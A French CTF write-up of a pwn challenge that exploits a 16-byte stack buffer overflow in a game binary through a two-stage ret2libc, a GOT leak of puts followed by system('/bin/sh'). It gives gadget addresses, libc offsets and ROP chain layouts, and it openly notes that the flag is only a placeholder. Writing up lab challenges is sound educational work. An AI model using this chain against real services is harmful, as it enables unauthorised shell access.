# Writeup — Last Key (Final Key)
**Catégorie :** pwn — **Cible :** `last_key` (ELF x86-64, service distant `cible:1337`) — **Flag :** `HTB{f4k3_fl4g_4_t35t1ng}` *(placeholder — vrai flag non obtenu, voir §Flag)*

## Résumé
Mini-jeu en C vulnérable : après avoir gagné la partie (amener `@` sur l'œuf `*`), on atteint la fonction `set_score` qui lit un pseudo dans un buffer de 16 octets avec `fgets(..., 0x80, stdin)` → **stack buffer overflow**. Binaire sans canary et sans PIE, mais NX actif : on fait un **ret2libc en 2 temps** (fuite de `puts` via la GOT, puis `system("/bin/sh")`).

## Reconnaissance
```
Arch:    amd64-64-little
RELRO:   Full RELRO
Stack:   No canary found
NX:      enabled
PIE:     No PIE (0x400000)
RUNPATH: ./glibc/      (libc fournie : Ubuntu glibc 2.35-0ubuntu3.1)
```
Points clés : **pas de PIE** → les adresses du binaire (gadgets, PLT, GOT) sont fixes. **Pas de canary** → un débordement de pile n'est pas détecté. **NX** → pas de shellcode sur la pile, donc ROP / ret2libc. La libc étant fournie, les offsets internes sont connus ; seule la base ASLR de la libc manque et sera leakée.

## Vulnérabilité
Fonction `set_score` (0x401687), appelée seulement après avoir gagné le jeu :
```
sub    rsp,0x10                 ; buffer local [rbp-0x10] = 16 octets
call   getchar@plt             ; mange 1 octet du flux avant la lecture
lea    rax,[rbp-0x10]
mov    esi,0x80                 ; fgets(buf, 0x80, stdin)  -> jusqu'à 128 octets
call   fgets@plt
```
`fgets` autorise 128 octets dans un buffer de 16 → débordement de l'adresse de retour. **Offset = 16 (buffer) + 8 (saved rbp) = 24** octets avant l'adresse de retour.

Deux contraintes pratiques :
- **Atteindre le prompt vulnérable** : `set_score` n'est atteint qu'après avoir gagné. Chaque `r` déplace `@` d'une case ; `beat_game()` lit la carte affichée et envoie exactement `position('*') − position('@')` fois `r`.
- **`getchar()` avant `fgets`** : il consomme 1 octet, donc chaque payload est précédée d'un octet bidon (`'X'`).

## Exploitation
ret2libc classique, ROP sur gadgets fixes du binaire :
```
POP_RDI  = 0x40178d   (pop rdi ; ret)
RET      = 0x40101a   (ret, pour alignement de pile)
puts@plt = 0x401100
puts@got = 0x403f88
set_score= 0x401687   (point de ré-entrée pour rejouer le prompt)
```

**Étape 1 — fuite libc.** On appelle `puts(puts@got)` : la GOT contient l'adresse réelle de `puts` en libc, que `puts` imprime. Puis on retourne dans `set_score` pour redemander une saisie (boucle).
```
['A'*24]  POP_RDI  puts@got  puts@plt  set_score
```
`base_libc = leak_puts − libc.symbols["puts"]` (puts à l'offset `0x80ed0` dans la libc 2.35 fournie).

**Étape 2 — shell.** Avec la base libc connue, on appelle `system("/bin/sh")`. Un `ret` nu est ajouté avant pour réaligner la pile sur 16 octets (sinon le `movaps` interne à `system` segfault).
```
['A'*24]  RET  POP_RDI  &"/bin/sh"  &system
```
`system = 0x50d60`, `"/bin/sh" = 0x1d8698` (offsets dans la libc fournie). On obtient un shell et on lit `flag.txt`.

L'exploit complet est dans `exploit.py` (pwntools) : `beat_game()` bat le jeu, puis les deux chaînes ROP. Local : `python3 exploit.py` ; distant : `python3 exploit.py REMOTE HOST=cible PORT=1337`.

## Flag
Le challenge est **résolu techniquement** (shell obtenu, exploit fiable), mais **le vrai flag n'est pas dans le matériel disponible**. Le `flag.txt` du dossier `challenge/` est un placeholder (`HTB{f4k3_fl4g_4_t35t1ng}`) et aucune instance distante réelle n'a été jointe (`HOST=cible PORT=1337` sont des valeurs d'exemple). Lancé contre l'instance officielle, la même payload imprimerait le flag réel.

**Flag (placeholder) :** `HTB{f4k3_fl4g_4_t35t1ng}`

## Fichiers clés
- `/home/felix/Downloads/ctf/pwn_Final_Key/exploit.py` — exploit pwntools final (ret2libc 2 temps)
- `/home/felix/Downloads/ctf/pwn_Final_Key/challenge/last_key` — binaire vulnérable (no PIE, no canary)
- `/home/felix/Downloads/ctf/pwn_Final_Key/challenge/glibc/libc.so.6` — libc fournie (Ubuntu glibc 2.35-0ubuntu3.1)
- `/home/felix/Downloads/ctf/pwn_Final_Key/challenge/glibc/ld-linux-x86-64.so.2` — loader (RUNPATH `./glibc/`)
- `/home/felix/Downloads/ctf/pwn_Final_Key/challenge/flag.txt` — placeholder
